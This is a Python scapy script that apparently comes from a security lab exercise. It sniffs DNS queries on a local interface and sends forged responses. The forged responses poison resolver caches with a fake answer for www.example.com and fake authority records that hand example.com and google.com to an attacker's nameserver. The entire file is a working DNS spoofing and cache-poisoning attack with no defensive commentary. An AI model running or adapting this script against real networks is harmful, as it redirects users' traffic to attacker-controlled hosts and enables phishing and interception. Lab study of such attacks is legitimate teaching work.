#!/usr/bin/env python3
from scapy.all import *

# Define target domain and fake information
TARGET_DOMAIN = "www.example.com"
FAKE_NS = "ns.attacker32.com"
FAKE_IP = "10.9.0.153"  # IP address of attacker's nameserver

# Function to spoof DNS response
def spoof_dns(pkt):
    if DNS in pkt and TARGET_DOMAIN in pkt[DNS].qd.qname.decode('utf-8'):
        print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

        # Create spoofed DNS response
        ip = IP(src=pkt[IP].dst, dst=pkt[IP].src)  # Swap src and dst IPs
        udp = UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport)  # Swap UDP ports

        # Answer Section (Fake answer for TARGET_DOMAIN)
        anssec = DNSRR(rrname=pkt[DNS].qd.qname, ttl=300, rdata=FAKE_IP)

        # Authority Section (Fake NS records for multiple domains)
        authsec1 = DNSRR(rrname="example.com", type=2, ttl=259200, rdata=FAKE_NS)
        authsec2 = DNSRR(rrname="google.com", type=2, ttl=259200, rdata=FAKE_NS)

        # Additional Section (IP address for fake nameserver)
        addsec = DNSRR(rrname=FAKE_NS, ttl=300, rdata=FAKE_IP)

        # Create full DNS response packet
        dns = DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd, an=anssec, ns=authsec1/authsec2, ar=addsec)
        spoofpkt = ip / udp / dns  # Assemble packet

        # Send the spoofed packet
        send(spoofpkt, verbose=0)
        print(f"Sent spoofed DNS response for {TARGET_DOMAIN}, affecting example.com and google.com.")

# Sniff DNS packets and respond
myFilter = "udp port 53"  # Filter for DNS packets
pkt = sniff(iface="br-b7f314cda2c9", filter=myFilter, prn=spoof_dns)
